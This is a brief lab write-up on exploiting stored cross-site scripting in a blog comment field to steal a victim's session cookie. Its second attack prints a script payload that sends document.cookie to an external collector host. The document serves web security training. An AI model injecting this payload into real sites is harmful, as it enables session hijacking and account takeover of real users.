## Lab: Exploiting cross-site scripting to steal cookies

### Goal
Steal victim's cookies.

### Vulnerability
Website allows **XSS** that allows `comment` field inside `<form>` to execute **JS** code.

### Attack 1:
1. Inject `13-attack.html` in the inside `<form>` `comment`.
2. Wait for victim to visit.
3. Visit the blog and will see victim's `cookie` posted.
4. Go to `/my-account` and send it to **Burp Repeater**.
5. Replace the stolen `cookie`.
6. Victim visits the page and the comment on his/her behalf is posted with the cookie.
![alt text](image.png)

### Attack 2:
1. **Burp Collaborator** is require to capture external DNS/HTTP interaction. click "**Copy to clipboard**"
2. Paste the link below
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
    method: 'POST',
    mode: 'no-cors',
    body:document.cookie
});
</script>
```
3. Post a `comment` inserting the payload.
4. In **Burp Collaborator** click "**Poll now**"
